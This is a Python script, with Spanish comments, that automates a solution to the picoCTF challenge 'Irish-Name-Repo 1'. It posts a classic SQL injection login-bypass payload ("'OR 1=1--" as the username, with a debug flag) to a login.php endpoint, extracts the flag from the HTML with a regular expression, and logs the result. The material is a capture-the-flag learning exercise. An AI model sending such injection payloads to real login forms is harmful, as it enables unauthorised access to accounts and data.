import re
import requests
from datetime import datetime

#Variables Goblales de  URL y Enpoint  
BASE_URL = ""
ENDPOINT = "/login.php"
NOMBRE_EJERCICIO="Irish-Name-Repo 1"


def extraer_flag(html):
    """
    Extrae una flag con formato picoCTF{...} desde el HTML recibido.
    para taer la bandera 
    """
    patron = r"picoCTF\{[^}]+\}"
    resultado = re.search(patron, html)

    if resultado:
        return resultado.group(0)

    return None

def guardar_log(nombre_archivo, contenido):
    """
    Guarda el contenido recibido dentro de un archivo .log.
    Si el archivo no existe, lo crea.
    Si ya existe, agrega la información al final.
    """

    with open(nombre_archivo, "a", encoding="utf-8") as archivo:
        archivo.write(contenido)
        archivo.write("\n" + "=" * 80 + "\n\n")



def resolver_irish_repo():
    """
    Automatiza la solución del reto Irish-Name-Repo 1.
    En viando la peticion post con el payload configurable 
    para que envie el informe de la respuesta y la bandera 
    """
    url = BASE_URL + ENDPOINT
    
    fecha_ejecucion = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    #Array donde se almacena las conciones para constrir el archivo 
    resultado_log = []
    resultado_log.append(f"Fecha/hora de ejecución: {fecha_ejecucion}")
    resultado_log.append(f"Reto ejecutado: {NOMBRE_EJERCICIO}")
    resultado_log.append(f"URL analizada: {url}")
    resultado_log.append("Payloads probados:")


    
    #Payload que se envia a la peticion a los campos de login 
    datos_post = {
        "username": "'OR 1=1--",
        "password": "test",
        "debug": "1"
    }
    resultado_log.append(f"- {datos_post}")
    resultado_log.append("\nResultados:")
    try:
        print(f"[INFO] Enviando petición POST a: {url}")

        respuesta = requests.post(url, data=datos_post, timeout=10)

        print(f"[INFO] Código HTTP recibido: {respuesta.status_code}")
        resultado_log.append(f"\nPayload enviado: {datos_post}")
        resultado_log.append(f"Código HTTP: {respuesta.status_code}")

        if respuesta.status_code != 200:
            print("[ERROR] La petición no fue exitosa.")
            
            return

        flag = extraer_flag(respuesta.text)
        respuesta_html=(respuesta.text)
        

        if flag:
            
            resultado_log.append(f"Resultado: Flag encontrada: {flag}")
            guardar_log(NOMBRE_EJERCICIO, "\n".join(resultado_log))
            print(f"\n[INFO] Resultado guardado en: {NOMBRE_EJERCICIO}")
        else:
          resultado_log.append("[ERROR] No se encontró la flag en la respuesta HTML.")
          resultado_log.append("[SUGERENCIA] Verifica la URL, el endpoint y los nombres de los campos.")
          resultado_log.append("Respuesta de la pagina ")
          resultado_log.append(respuesta_html)
          guardar_log(NOMBRE_EJERCICIO, "\n".join(resultado_log))
          print(f"\n[INFO] Resultado guardado en: {NOMBRE_EJERCICIO}")
            

    except requests.exceptions.RequestException as error:
        print(f"[ERROR] Falló la petición HTTP: {error}")


if __name__ == "__main__":
    resolver_irish_repo()